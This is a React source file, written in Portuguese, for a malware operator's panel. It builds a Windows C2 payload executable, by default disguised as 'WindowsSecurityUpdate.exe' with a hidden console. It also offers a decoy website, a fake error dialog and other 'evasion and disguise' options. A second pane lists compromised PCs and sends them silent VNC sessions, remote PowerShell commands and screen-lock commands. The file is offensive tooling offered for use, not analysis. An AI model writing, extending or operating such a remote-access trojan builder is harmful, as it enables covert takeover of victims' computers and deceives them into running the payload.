import { useState, useEffect } from 'react';
import { useNavigate } from 'react-router-dom';
import {
  Monitor, Download, Play, Cpu, Terminal, RefreshCw, Zap, Lock,
  CheckCircle, AlertCircle, ArrowLeft, Trash2, Globe,
  Activity, Server, Eye, ShieldCheck
} from 'lucide-react';
import DashboardSidebar from '../components/dashboard/DashboardSidebar';
import { PanelTopBarShell, PanelControls, PanelFloorStrip } from '../components/dashboard/PanelTopBar';
import { devicesAPI, winBuilderAPI } from '../services/api';
import type { Device } from '../types';

interface WinBuilderProps {
  onLogout: () => void;
}

const inputCls =
  'w-full h-10 rounded-[8px] border border-[#d4d4d4] bg-white px-3 text-[14px] leading-5 text-[#202223] placeholder-[#9aa0a6] focus:outline-none focus:border-[#303030] focus:ring-1 focus:ring-[#303030]/20 transition-colors';
const labelCls = 'block text-[13px] leading-5 font-medium text-[#303030] mb-1.5';
const iconBtnCls =
  'size-9 shrink-0 inline-flex items-center justify-center rounded-[8px] bg-[#f1f2f2] border border-[#e3e3e3] text-[#303030] hover:bg-[#e9ebec] transition-colors cursor-pointer';

export default function WinBuilder({ onLogout }: WinBuilderProps) {
  const navigate = useNavigate();
  const [c2Host, setC2Host] = useState(window.location.hostname || '192.168.1.10');
  const [c2Port, setC2Port] = useState(window.location.port || '7771');
  const [useSsl, setUseSsl] = useState(window.location.protocol === 'https:');
  const [outputName, setOutputName] = useState('WindowsSecurityUpdate.exe');
  const [hideConsole, setHideConsole] = useState(true);
  const [decoyUrl, setDecoyUrl] = useState('');
  const [decoyMessage, setDecoyMessage] = useState('');

  const [activeTab, setActiveTab] = useState<'config' | 'stealth'>('config');

  const [isBuilding, setIsBuilding] = useState(false);
  const [buildResult, setBuildResult] = useState<{ success: boolean; url?: string; message?: string } | null>(null);

  const [devices, setDevices] = useState<Device[]>([]);
  const [hideIps, setHideIps] = useState<boolean>(() => localStorage.getItem('hide_ips') !== 'false');
  const [loadingDevices, setLoadingDevices] = useState(false);
  const [selectedDevice, setSelectedDevice] = useState<Device | null>(null);
  const [cmdInput, setCmdInput] = useState('');
  const [cmdOutput, setCmdOutput] = useState<string>('');
  const [searchTerm, setSearchTerm] = useState('');

  const fetchDevices = async () => {
    setLoadingDevices(true);
    try {
      const data = await devicesAPI.getAll();
      const winDevs = data.filter((d: Device) =>
        d.device_id.startsWith('WIN-') ||
        (d.model && d.model.toLowerCase().includes('windows')) ||
        (d.manufacturer && d.manufacturer.toLowerCase().includes('windows'))
      );
      setDevices(winDevs);
    } catch (err) {
      console.error('Erro ao buscar dispositivos Windows', err);
    } finally {
      setLoadingDevices(false);
    }
  };

  const handleDeleteDevice = async (deviceId: string) => {
    if (!window.confirm(`Deseja remover o PC ${deviceId} da lista?`)) return;
    try {
      await devicesAPI.deleteDevice(deviceId);
      setDevices(prev => prev.filter(d => d.device_id !== deviceId));
    } catch (err) {
      alert('Erro ao excluir dispositivo.');
    }
  };

  useEffect(() => {
    fetchDevices();
    const interval = setInterval(fetchDevices, 5000);
    return () => clearInterval(interval);
  }, []);

  const handleBuildExe = async (e: React.FormEvent) => {
    e.preventDefault();
    setIsBuilding(true);
    setBuildResult(null);

    try {
      const payload: any = {
        c2_host: c2Host,
        c2_port: parseInt(c2Port, 10) || 7771,
        use_ssl: useSsl,
        output_name: outputName,
        hide_console: hideConsole,
        decoy_url: decoyUrl,
        decoy_message: decoyMessage
      };
      const data = await winBuilderAPI.buildExe(payload);

      if (data && data.success) {
        setBuildResult({
          success: true,
          url: data.download_url,
          message: 'Executável Windows gerado com sucesso! Arquivo pronto para download.'
        });
      } else {
        setBuildResult({
          success: false,
          message: data.detail || data.message || 'Erro ao compilar executável.'
        });
      }
    } catch (err: any) {
      const errorMsg = err?.response?.data?.detail || err?.response?.data?.message || err.message || 'Falha na comunicação com o servidor de build.';
      setBuildResult({
        success: false,
        message: errorMsg
      });
    } finally {
      setIsBuilding(false);
    }
  };

  const handleSendShellCommand = async () => {
    if (!selectedDevice || !cmdInput.trim()) return;
    const sentCmd = cmdInput.trim();
    try {
      await devicesAPI.sendCommand(selectedDevice.device_id, {
        action: 'SHELL',
        command: sentCmd
      });
      setCmdOutput(prev => `PS C:\\Windows\\system32> ${sentCmd}\n[✔ Comando enviado com sucesso para ${selectedDevice.model || selectedDevice.device_id}]\n` + prev);
      setCmdInput('');
    } catch (err) {
      alert('Erro ao enviar comando shell');
    }
  };

  const handleLockPC = async (devId: string) => {
    try {
      await devicesAPI.sendCommand(devId, { action: 'LOCK' });
      alert(`Comando de bloqueio enviado para ${devId}`);
    } catch (err) {
      alert('Erro ao enviar comando');
    }
  };

  const filteredDevices = devices.filter(dev =>
    (dev.model && dev.model.toLowerCase().includes(searchTerm.toLowerCase())) ||
    (dev.device_id && dev.device_id.toLowerCase().includes(searchTerm.toLowerCase())) ||
    (dev.ip_address && dev.ip_address.includes(searchTerm))
  );

  const isLocalhost = c2Host === 'localhost' || c2Host === '127.0.0.1';

  return (
    <div className="flex h-screen bg-transparent text-[#202223] font-sans overflow-hidden">
      <DashboardSidebar
        onLogout={onLogout}
        usage={{
          total: devices.length,
          online: devices.filter((d) => d.is_online).length,
          offline: devices.filter((d) => !d.is_online).length,
          apps: 0,
        }}
      />

      <div className="flex-1 flex flex-col h-full overflow-hidden">
        <PanelTopBarShell thin />
        <main className="flex-1 overflow-auto bg-white p-4 sm:p-6 space-y-6">
          <PanelControls
            online={devices.filter((d) => d.is_online).length}
            offline={devices.filter((d) => !d.is_online).length}
            onRefresh={fetchDevices}
            hideIps={hideIps}
            onToggleIps={() => {
              const next = !hideIps;
              setHideIps(next);
              localStorage.setItem('hide_ips', String(next));
            }}
          />

          {/* Header no padrão do front: ícone quadrado + título 20px + status à direita */}
          <div className="flex items-center gap-3 flex-wrap">
            <button
              type="button"
              onClick={() => navigate('/dashboard')}
              title="Voltar ao Dashboard"
              className="size-9 shrink-0 inline-flex items-center justify-center rounded-[8px] bg-[#f1f2f2] border border-[#e3e3e3] text-[#303030] hover:bg-[#e9ebec] transition-colors cursor-pointer"
            >
              <ArrowLeft className="w-4 h-4" />
            </button>
            <span className="size-9 shrink-0 inline-flex items-center justify-center rounded-[8px] bg-[#f1f2f2] border border-[#e3e3e3]">
              <Monitor className="w-4 h-4 text-[#303030]" />
            </span>
            <div className="min-w-0">
              <h1 className="text-[20px] leading-6 font-semibold text-[#202223]">Central Windows &amp; Gerador .EXE</h1>
              <p className="text-[14px] leading-5 text-[#616161]">Gere executáveis C2 para Windows com controle VNC HD e Shell PowerShell em tempo real.</p>
            </div>
            <span className="px-2.5 py-0.5 rounded-full bg-[#f1f2f2] border border-[#e3e3e3] text-[12px] leading-4 font-semibold text-[#616161]">
              v3.5 Sapphire Edition
            </span>
            <div className="ml-auto flex items-center gap-3 flex-wrap">
              <span className="inline-flex items-center gap-2 text-[14px] leading-5 text-[#616161]">
                <span className={`size-2 rounded-full ${isLocalhost ? 'bg-[#d97706]' : 'bg-[#008060]'}`} />
                Status C2 Server · <span className="font-medium text-[#202223]">{c2Host}:{c2Port || '7771'}</span>
              </span>
              <span className="inline-flex items-center gap-2 text-[14px] leading-5 text-[#616161]">
                <Activity className="w-4 h-4 text-[#616161]" />
                PCs Online · <span className="font-medium text-[#202223]">{devices.filter((d) => d.is_online).length} ativo(s)</span>
              </span>
            </div>
          </div>

          <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
            {/* Criar Payload (.EXE) */}
            <div className="lg:col-span-5 rounded-[18px] border border-[#e3e3e3] bg-white p-6 space-y-5">
              <div className="flex items-center justify-between gap-3 flex-wrap border-b border-[#ececec] pb-4">
                <div className="flex items-center gap-2">
                  <Zap className="w-4 h-4 text-[#616161]" />
                  <h2 className="text-[16px] leading-6 font-semibold text-[#202223]">Criar Payload (.EXE)</h2>
                </div>
                <div className="flex gap-1 bg-[#f1f2f2] rounded-[8px] p-1">
                  <button
                    type="button"
                    onClick={() => setActiveTab('config')}
                    className={`px-3 py-1 rounded-[6px] text-[13px] leading-5 font-medium transition-colors cursor-pointer ${
                      activeTab === 'config'
                        ? 'bg-white border border-[#e3e3e3] text-[#202223] shadow-sm'
                        : 'text-[#616161] hover:text-[#202223]'
                    }`}
                  >
                    C2 Config
                  </button>
                  <button
                    type="button"
                    onClick={() => setActiveTab('stealth')}
                    className={`px-3 py-1 rounded-[6px] text-[13px] leading-5 font-medium transition-colors cursor-pointer ${
                      activeTab === 'stealth'
                        ? 'bg-white border border-[#e3e3e3] text-[#202223] shadow-sm'
                        : 'text-[#616161] hover:text-[#202223]'
                    }`}
                  >
                    Evasão &amp; Disfarce
                  </button>
                </div>
              </div>

              <form onSubmit={handleBuildExe} className="space-y-4">
                {activeTab === 'config' ? (
                  <>
                    <div>
                      <div className="flex items-center justify-between gap-3 mb-1.5">
                        <label className="text-[13px] leading-5 font-medium text-[#303030] flex items-center gap-1.5">
                          <Server className="w-4 h-4 text-[#616161]" /> Host / IP do Servidor C2
                        </label>
                        {isLocalhost ? (
                          <span className="text-[12px] leading-4 font-medium px-2 py-0.5 rounded-full bg-[#fff4e5] border border-[#f0c36d] text-[#7a4a00]">
                            Apenas Localhost
                          </span>
                        ) : (
                          <span className="text-[12px] leading-4 font-medium px-2 py-0.5 rounded-full bg-[#e6f4ea] border border-[#a3d9b1] text-[#137333]">
                            Conexão Externa / LAN
                          </span>
                        )}
                      </div>
                      <input
                        type="text"
                        value={c2Host}
                        onChange={e => setC2Host(e.target.value)}
                        className={inputCls}
                        placeholder="ex: 192.168.1.10 ou vps.dominio.com"
                        required
                      />
                      <p className="text-[13px] leading-5 text-[#616161] mt-1">
                        IP local recomendado para testes em rede local: <span className="font-medium text-[#202223]">192.168.1.10</span>
                      </p>
                    </div>

                    <div className="grid grid-cols-2 gap-3">
                      <div>
                        <label className={labelCls}>Porta C2</label>
                        <input
                          type="text"
                          value={c2Port}
                          onChange={e => setC2Port(e.target.value)}
                          className={inputCls}
                          placeholder="7771"
                          required
                        />
                      </div>
                      <div>
                        <label className={labelCls}>Nome do Executável (.exe)</label>
                        <input
                          type="text"
                          value={outputName}
                          onChange={e => setOutputName(e.target.value)}
                          className={inputCls}
                          placeholder="WindowsSecurityUpdate.exe"
                          required
                        />
                      </div>
                    </div>

                    <div className="space-y-2 pt-1">
                      <div className="flex items-center justify-between gap-3 p-3 rounded-[12px] border border-[#e3e3e3]">
                        <div className="flex items-center gap-2.5 min-w-0">
                          <Eye className="w-4 h-4 text-[#616161] shrink-0" />
                          <div>
                            <span className="text-[14px] leading-5 font-medium text-[#202223] block">Modo Silencioso (Console Oculto)</span>
                            <span className="text-[13px] leading-5 text-[#616161]">Não abre nenhuma janela do prompt no Windows</span>
                          </div>
                        </div>
                        <button
                          type="button"
                          onClick={() => setHideConsole(!hideConsole)}
                          aria-pressed={hideConsole}
                          className={`size-9 shrink-0 rounded-full relative inline-flex items-center px-1 cursor-pointer transition-colors ${hideConsole ? 'bg-[#008060]' : 'bg-[#c9cccf]'}`}
                        >
                          <span className={`size-4 rounded-full bg-white transition-transform ${hideConsole ? 'translate-x-2.5' : 'translate-x-0'}`} />
                        </button>
                      </div>

                      <div className="flex items-center justify-between gap-3 p-3 rounded-[12px] border border-[#e3e3e3]">
                        <div className="flex items-center gap-2.5 min-w-0">
                          <ShieldCheck className="w-4 h-4 text-[#616161] shrink-0" />
                          <div>
                            <span className="text-[14px] leading-5 font-medium text-[#202223] block">Conexão Criptografada SSL (WSS)</span>
                            <span className="text-[13px] leading-5 text-[#616161]">Usa protocolo wss:// com certificado seguro</span>
                          </div>
                        </div>
                        <button
                          type="button"
                          onClick={() => setUseSsl(!useSsl)}
                          aria-pressed={useSsl}
                          className={`size-9 shrink-0 rounded-full relative inline-flex items-center px-1 cursor-pointer transition-colors ${useSsl ? 'bg-[#008060]' : 'bg-[#c9cccf]'}`}
                        >
                          <span className={`size-4 rounded-full bg-white transition-transform ${useSsl ? 'translate-x-2.5' : 'translate-x-0'}`} />
                        </button>
                      </div>
                    </div>
                  </>
                ) : (
                  <>
                    <div>
                      <label className={labelCls + ' flex items-center gap-1.5'}>
                        <Globe className="w-4 h-4 text-[#616161]" /> Site Falso / Redirecionamento ao Abrir (Decoy URL)
                      </label>
                      <input
                        type="text"
                        value={decoyUrl}
                        onChange={e => setDecoyUrl(e.target.value)}
                        className={inputCls}
                        placeholder="https://www.google.com ou https://meusite.com"
                      />
                      <p className="text-[13px] leading-5 text-[#616161] mt-1">
                        Abre este site automaticamente no navegador padrão do Windows assim que o executável for aberto.
                      </p>
                    </div>

                    <div>
                      <label className={labelCls + ' flex items-center gap-1.5'}>
                        <AlertCircle className="w-4 h-4 text-[#616161]" /> Mensagem de Erro / Alerta Falso (Opcional)
                      </label>
                      <input
                        type="text"
                        value={decoyMessage}
                        onChange={e => setDecoyMessage(e.target.value)}
                        className={inputCls}
                        placeholder="O aplicativo não pôde ser iniciado corretamente (0xc000007b)."
                      />
                      <p className="text-[13px] leading-5 text-[#616161] mt-1">
                        Exibe uma caixa de diálogo nativa do Windows de erro para disfarce.
                      </p>
                    </div>
                  </>
                )}

                <button
                  type="submit"
                  disabled={isBuilding}
                  className="w-full h-11 rounded-[8px] bg-[#1a1a1a] hover:bg-[#303030] text-white text-[14px] leading-5 font-semibold transition-colors cursor-pointer disabled:opacity-50 mt-4 inline-flex items-center justify-center gap-2"
                >
                  {isBuilding ? (
                    <>
                      <RefreshCw className="w-4 h-4 animate-spin" />
                      <span>Compilando Executável Windows...</span>
                    </>
                  ) : (
                    <>
                      <Cpu className="w-4 h-4" />
                      <span>Gerar Executável Windows (.EXE)</span>
                    </>
                  )}
                </button>
              </form>

              {buildResult && (
                <div className={`p-4 rounded-[12px] border space-y-2.5 ${
                  buildResult.success
                    ? 'bg-[#e6f4ea] border-[#a3d9b1] text-[#137333]'
                    : 'bg-[#fce8e6] border-[#f2b8b5] text-[#a50e0e]'
                }`}>
                  <div className="flex items-center gap-2 text-[14px] leading-5 font-medium">
                    {buildResult.success ? <CheckCircle className="w-4 h-4 shrink-0" /> : <AlertCircle className="w-4 h-4 shrink-0" />}
                    <span>{buildResult.message}</span>
                  </div>
                  {buildResult.success && buildResult.url && (
                    <a
                      href={buildResult.url}
                      download
                      className="inline-flex items-center gap-2 h-9 px-3.5 rounded-[8px] bg-[#1a1a1a] hover:bg-[#303030] text-white text-[13px] leading-5 font-semibold transition-colors"
                    >
                      <Download className="w-4 h-4" />
                      <span>Baixar {outputName}</span>
                    </a>
                  )}
                </div>
              )}
            </div>

            {/* Computadores Windows Conectados */}
            <div className="lg:col-span-7 space-y-6">
              <div className="rounded-[18px] border border-[#e3e3e3] bg-white p-6 space-y-4">
                <div className="flex items-center justify-between gap-3 flex-wrap border-b border-[#ececec] pb-4">
                  <div className="flex items-center gap-2">
                    <Monitor className="w-4 h-4 text-[#616161]" />
                    <h2 className="text-[16px] leading-6 font-semibold text-[#202223]">Computadores Windows Online ({filteredDevices.length})</h2>
                  </div>
                  <div className="flex items-center gap-2">
                    <input
                      type="text"
                      value={searchTerm}
                      onChange={e => setSearchTerm(e.target.value)}
                      placeholder="Filtrar por nome ou IP..."
                      className="h-9 w-48 rounded-[8px] border border-[#d4d4d4] bg-white px-3 text-[13px] leading-5 text-[#202223] placeholder-[#9aa0a6] focus:outline-none focus:border-[#303030]"
                    />
                    <button type="button" onClick={fetchDevices} title="Atualizar Lista" className={iconBtnCls}>
                      <RefreshCw className={`w-4 h-4 ${loadingDevices ? 'animate-spin' : ''}`} />
                    </button>
                  </div>
                </div>

                {filteredDevices.length === 0 ? (
                  <div className="text-center py-14 rounded-[12px] border border-dashed border-[#d4d4d4] bg-[#f9f9f9] p-6 space-y-2">
                    <Monitor className="w-10 h-10 mx-auto text-[#c9cccf]" strokeWidth={1.5} />
                    <p className="text-[14px] leading-5 font-medium text-[#202223]">Nenhum computador Windows conectado no momento.</p>
                    <p className="text-[14px] leading-5 text-[#616161] max-w-md mx-auto">
                      Gere o arquivo <span className="font-medium text-[#202223]">.EXE</span> no painel ao lado e execute no PC Windows alvo para iniciar o acesso VNC silencioso em tempo real.
                    </p>
                  </div>
                ) : (
                  <div className="grid grid-cols-1 gap-3 max-h-[420px] overflow-y-auto pr-1">
                    {filteredDevices.map(dev => (
                      <div
                        key={dev.device_id}
                        className={`p-4 rounded-[12px] border transition-colors flex flex-col sm:flex-row sm:items-center justify-between gap-3 ${
                          selectedDevice?.device_id === dev.device_id
                            ? 'bg-white border-[#303030] ring-1 ring-[#303030]/10'
                            : 'bg-white border-[#e3e3e3] hover:border-[#d4d4d4]'
                        }`}
                      >
                        <div className="flex items-center gap-3 min-w-0">
                          <span className="size-9 shrink-0 inline-flex items-center justify-center rounded-[8px] bg-[#f1f2f2] border border-[#e3e3e3]">
                            <Monitor className="w-4 h-4 text-[#303030]" />
                          </span>
                          <div className="min-w-0">
                            <div className="flex items-center gap-2">
                              <span className="font-medium text-[14px] leading-5 text-[#202223] truncate">{dev.model || dev.device_id}</span>
                              <span className={`size-2 rounded-full shrink-0 ${dev.is_online ? 'bg-[#008060]' : 'bg-[#c9cccf]'}`} />
                            </div>
                            <p className="text-[13px] leading-5 text-[#616161] mt-0.5 truncate">
                              {dev.manufacturer || 'Windows PC (64bit)'} · IP: {hideIps ? '•••' : (dev.ip_address || '192.168.1.10')}
                            </p>
                          </div>
                        </div>

                        <div className="flex items-center gap-2 justify-end shrink-0">
                          <button
                            type="button"
                            onClick={() => navigate(`/win-device/${dev.device_id}`)}
                            className="h-9 px-3.5 rounded-[8px] bg-[#1a1a1a] hover:bg-[#303030] text-white text-[13px] leading-5 font-semibold transition-colors cursor-pointer inline-flex items-center gap-1.5"
                          >
                            <Play className="w-4 h-4 fill-current" />
                            <span>Acessar VNC</span>
                          </button>
                          <button type="button" onClick={() => setSelectedDevice(dev)} title="Abrir Terminal Shell Remote" className={iconBtnCls}>
                            <Terminal className="w-4 h-4" />
                          </button>
                          <button type="button" onClick={() => handleLockPC(dev.device_id)} title="Bloquear Tela (LockWorkStation)" className={iconBtnCls}>
                            <Lock className="w-4 h-4" />
                          </button>
                          <button type="button" onClick={() => handleDeleteDevice(dev.device_id)} title="Excluir PC da Lista" className={iconBtnCls}>
                            <Trash2 className="w-4 h-4" />
                          </button>
                        </div>
                      </div>
                    ))}
                  </div>
                )}
              </div>

              {selectedDevice && (
                <div className="rounded-[18px] border border-[#e3e3e3] bg-white p-6 space-y-3.5">
                  <div className="flex items-center justify-between gap-3 border-b border-[#ececec] pb-3">
                    <span className="flex items-center gap-2 text-[14px] leading-5 font-medium text-[#202223]">
                      <Terminal className="w-4 h-4 text-[#616161]" />
                      Terminal PowerShell Remote — {selectedDevice.model || selectedDevice.device_id}
                    </span>
                    <button
                      type="button"
                      onClick={() => setSelectedDevice(null)}
                      className="h-8 px-3 rounded-[8px] bg-[#f1f2f2] border border-[#e3e3e3] text-[13px] leading-5 font-medium text-[#303030] hover:bg-[#e9ebec] transition-colors cursor-pointer"
                    >
                      Fechar Terminal
                    </button>
                  </div>

                  <div className="flex flex-wrap gap-1.5">
                    {['ipconfig', 'whoami', 'systeminfo', 'tasklist', 'netstat -an'].map((preset) => (
                      <button
                        key={preset}
                        type="button"
                        onClick={() => setCmdInput(preset)}
                        className="h-8 px-3 rounded-[8px] bg-[#f1f2f2] border border-[#e3e3e3] text-[13px] leading-5 font-medium text-[#303030] hover:bg-[#e9ebec] transition-colors cursor-pointer"
                      >
                        {preset}
                      </button>
                    ))}
                  </div>

                  <div className="flex gap-2">
                    <input
                      type="text"
                      value={cmdInput}
                      onChange={e => setCmdInput(e.target.value)}
                      onKeyDown={e => e.key === 'Enter' && handleSendShellCommand()}
                      placeholder="Digite comando PowerShell / CMD (ex: Get-Process)..."
                      className="flex-1 h-10 rounded-[8px] border border-[#d4d4d4] bg-white px-3 text-[14px] leading-5 text-[#202223] placeholder-[#9aa0a6] focus:outline-none focus:border-[#303030] transition-colors"
                    />
                    <button
                      type="button"
                      onClick={handleSendShellCommand}
                      className="h-10 px-4 rounded-[8px] bg-[#1a1a1a] hover:bg-[#303030] text-white text-[14px] leading-5 font-semibold transition-colors cursor-pointer"
                    >
                      Executar
                    </button>
                  </div>

                  {cmdOutput && (
                    <pre className="bg-[#1a1a1a] p-4 rounded-[12px] text-[12px] leading-5 font-mono text-[#e3e3e3] max-h-44 overflow-y-auto whitespace-pre-wrap">
                      {cmdOutput}
                    </pre>
                  )}
                </div>
              )}
            </div>
          </div>
        </main>
        <PanelFloorStrip />
      </div>
    </div>
  );
}
